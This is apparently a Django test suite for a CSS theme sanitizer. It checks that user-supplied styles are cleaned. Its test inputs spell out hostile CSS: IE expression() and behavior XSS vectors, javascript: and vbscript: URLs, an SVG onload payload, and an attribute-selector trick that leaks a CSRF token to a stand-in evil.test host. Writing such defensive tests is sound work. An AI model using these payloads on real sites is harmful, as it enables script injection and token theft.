import base64
from io import BytesIO
from pathlib import Path
from unittest import mock

from django.test import SimpleTestCase, override_settings
from PIL import Image

from apps.core.theme_sanitizer import (
    LUNASPIRE_ORIGIN_PLACEHOLDER,
    MAX_RAW_CSS_BYTES,
    MAX_RULES,
    STATIC_IMG_PLACEHOLDER,
    render_runtime_css,
    sanitize_theme_css,
)


def _make_png_bytes(width=4, height=4, color=(255, 0, 0, 255)) -> bytes:
    buf = BytesIO()
    Image.new("RGBA", (width, height), color).save(buf, format="PNG")
    return buf.getvalue()


def _make_png_data_uri(width=4, height=4) -> str:
    b64 = base64.b64encode(_make_png_bytes(width, height)).decode("ascii")
    return f"data:image/png;base64,{b64}"


class ThemeSanitizerSecurityTests(SimpleTestCase):
    def test_strips_ie6_xss_vectors_and_obfuscation(self):
        malicious_css = r"""
        * html img {
            behavior: expression(alert('xss'));
            -ms-behavior: url("https://evil.test/evil.htc");
            -moz-binding: url("https://evil.test/xbl.xml#xss");
            width: e\78 pression(alert(1));
            height: expr/**/ession(alert(2));
            background-image: url(javascript:alert(3));
            background: url("vbscript:msgbox(1)");
            filter: progid:DXImageTransform.Microsoft.AlphaImageLoader(src='https://evil.test/a.png');
            color: #ff0000;
        }
        """
        result = sanitize_theme_css(malicious_css)
        lowered = result.css.lower()
        self.assertNotIn("expression", lowered)
        self.assertNotIn("behavior", lowered)
        self.assertNotIn("-moz-binding", lowered)
        self.assertNotIn("javascript:", lowered)
        self.assertNotIn("vbscript:", lowered)
        self.assertNotIn("progid:", lowered)
        self.assertNotIn("evil.test", lowered)
        self.assertIn("color: #ff0000", lowered)
        self.assertTrue(result.warnings)

    def test_blocks_exfiltration_at_rules_and_selectors(self):
        malicious_css = """
        @import url("https://evil.test/leak.css");
        @font-face { font-family: Leak; src: url("https://evil.test/font.woff2"); }
        input[name="csrfmiddlewaretoken"][value^="a"] { background: url("https://evil.test/a"); }
        input[value^="b"] { background-color: #111; }
        meta[content^="secret"] { display: block; }
        div[data-csrf="1"] { color: red; }
        a::after { content: attr(href); }
        a.safe { color: #b4c7d9; }
        """
        result = sanitize_theme_css(malicious_css)
        lowered = result.css.lower()
        self.assertNotIn("@import", lowered)
        self.assertNotIn("@font-face", lowered)
        self.assertNotIn("csrfmiddlewaretoken", lowered)
        self.assertNotIn("[value", lowered)
        self.assertNotIn("[content", lowered)
        self.assertNotIn("data-csrf", lowered)
        self.assertNotIn("attr(", lowered)
        self.assertNotIn("evil.test", lowered)
        self.assertIn("a.safe", lowered)
        self.assertIn("color: #b4c7d9", lowered)

    def test_blocks_external_urls_and_svg_data_uris(self):
        svg_b64 = base64.b64encode(b"<svg onload=alert(1)></svg>").decode("ascii")
        css = f"""
        body {{
            background-image: url("https://external.example.com/bg.png");
            background-color: #152f56;
        }}
        .logo {{
            background: url("data:image/svg+xml;base64,{svg_b64}");
        }}
        .bad {{
            background: url("data:image/png;base64,bm90LWEtcG5n");
        }}
        """
        result = sanitize_theme_css(css, allowed_spire_hosts={"spire.lunastore.app"})
        self.assertNotIn("external.example.com", result.css)
        self.assertNotIn("svg+xml", result.css)
        self.assertNotIn("bm90LWEtcG5n", result.css)
        self.assertIn("background-color: #152f56", result.css)

    def test_allows_safe_features_and_rewrites_urls(self):
        png_uri = _make_png_data_uri()
        css = f"""
        /* ==UserStyle== @name Test ==/UserStyle== */
        @-moz-document domain("lunastore.app") {{
            body {{
                background: #020f23 url("{png_uri}");
            }}
            .header {{
                background: #3f78d6 url("asset:header-banner") no-repeat;
            }}
            .legacy-sprite {{
                background-image: url("../img/xhead1.e92280f6c255.png");
            }}
            .spire-img {{
                background-image: url("https://spire.ru.lunastore.app/public/aa/bb/test.png");
            }}
            .shim {{
                filter: alpha(opacity=0);
            }}
            div[style*="width: 280px"] {{
                width: 330px !important;
            }}
            @media screen and (max-width: 800px) {{
                .container {{ width: 95%; }}
            }}
            @keyframes pulse {{
                from {{ opacity: 0.5; }}
                to {{ opacity: 1; }}
            }}
        }}
        """
        result = sanitize_theme_css(
            css,
            asset_map={"header-banner": "public/0c/b1/banner.png"},
            allowed_spire_hosts={"spire.lunastore.app", "spire.ru.lunastore.app"},
        )
        self.assertIn('url("data:image/png;base64,', result.css)
        self.assertIn(f'url("{LUNASPIRE_ORIGIN_PLACEHOLDER}/public/0c/b1/banner.png")', result.css)
        self.assertIn(f'url("{STATIC_IMG_PLACEHOLDER}/xhead1.png")', result.css)
        self.assertIn(f'url("{LUNASPIRE_ORIGIN_PLACEHOLDER}/public/aa/bb/test.png")', result.css)
        self.assertIn("filter: alpha(opacity=0)", result.css)
        self.assertIn("div[style*=", result.css)
        self.assertIn("@media screen", result.css)
        self.assertIn("@keyframes pulse", result.css)
        self.assertNotIn("@-moz-document", result.css)
        self.assertEqual(len(result.css_hash), 16)

        with mock.patch(
            "apps.core.theme_sanitizer.staticfiles_storage.url",
            side_effect=lambda name: f"/staticfiles/{name}",
        ):
            runtime = render_runtime_css(result.css, spire_origin="//spire.ru.lunastore.app")
        self.assertIn('url("//spire.ru.lunastore.app/public/0c/b1/banner.png")', runtime)
        self.assertIn('url("/staticfiles/img/xhead1.png")', runtime)

    def test_rejects_oversized_css(self):
        with self.assertRaises(ValueError):
            sanitize_theme_css("a { color: red; }\n" * ((MAX_RAW_CSS_BYTES // 16) + 10))

    @override_settings(LUNASPIRE_URL="spire.lunastore.app")
    def test_sanitizes_user_provided_example_themes_if_present(self):
        samples = [
            (Path(r"c:\Users\fayzetwin\Downloads\tele\мішка фреди 🐖💨\глутастор.user.css"), False),
            (Path(r"c:\Users\fayzetwin\Downloads\tele\даня мюсли\fgdhsgdfgfdsgfsdhkjgfdshbj.css"), True),
        ]
        for path, expect_behavior_stripped in samples:
            if not path.is_file():
                continue
            raw = path.read_text(encoding="utf-8")
            result = sanitize_theme_css(raw, allowed_spire_hosts={"spire.lunastore.app"})
            self.assertTrue(result.css)
            self.assertEqual(len(result.css_hash), 16)
            self.assertNotIn("expression(", result.css.lower())
            self.assertNotIn("behavior:", result.css.lower())
            if expect_behavior_stripped:
                self.assertTrue(any("behavior" in w.lower() for w in result.warnings))
            else:
                self.assertIn('url("data:image/png;base64,', result.css)

    def test_blocks_quoted_ms_filter_progid_strings(self):
        css = """
        .x {
            -ms-filter: "progid:DXImageTransform.Microsoft.AlphaImageLoader(src='https://evil.com/x.png')";
            filter: "progid:DXImageTransform.Microsoft.Blur(pixelradius=2)";
            -webkit-filter: blur(2px);
        }
        """
        result = sanitize_theme_css(css)
        self.assertNotIn("progid", result.css.lower())
        self.assertNotIn("evil.com", result.css.lower())
        self.assertIn("-webkit-filter: blur(2px)", result.css)

    def test_blocks_literal_placeholders_and_runtime_handles_missing_static(self):
        css = f"""
        .spoof::after {{
            content: "{STATIC_IMG_PLACEHOLDER}/missing.png";
        }}
        .spoof2::before {{
            content: "{LUNASPIRE_ORIGIN_PLACEHOLDER}/public/x.png";
        }}
        .real {{
            color: #fff;
        }}
        """
        result = sanitize_theme_css(css)
        self.assertNotIn(STATIC_IMG_PLACEHOLDER, result.css)
        self.assertNotIn(LUNASPIRE_ORIGIN_PLACEHOLDER, result.css)
        self.assertIn(".real", result.css)

        with mock.patch(
            "apps.core.theme_sanitizer.staticfiles_storage.url",
            side_effect=ValueError("Missing staticfiles manifest entry"),
        ):
            runtime = render_runtime_css(
                f'body {{ background: url("{STATIC_IMG_PLACEHOLDER}/missing.png"); }}',
                spire_origin="//spire.lunastore.app",
            )
        self.assertEqual(runtime, 'body { background: url("/staticfiles/img/missing.png"); }')

    def test_keyframes_validates_selectors_and_enforces_rule_limit(self):
        css = """
        @keyframes pulse {
            from { opacity: 0.2; }
            50%, 100% { opacity: 1; }
            body { color: red; }
            50%, { opacity: 0.8; }
        }
        """
        result = sanitize_theme_css(css)
        self.assertIn("from {", result.css)
        self.assertIn("50%, 100% {", result.css)
        self.assertNotIn("body {", result.css)
        self.assertNotIn("0.8", result.css)

        kf_frames = "\n".join(f"{i % 100}% {{ opacity: 0.5; }}" for i in range(MAX_RULES + 50))
        big_result = sanitize_theme_css(f"@keyframes big {{\n{kf_frames}\n}}")
        self.assertLessEqual(big_result.rules_count, MAX_RULES)
        self.assertTrue(any("лимит правил" in w.lower() for w in big_result.warnings))
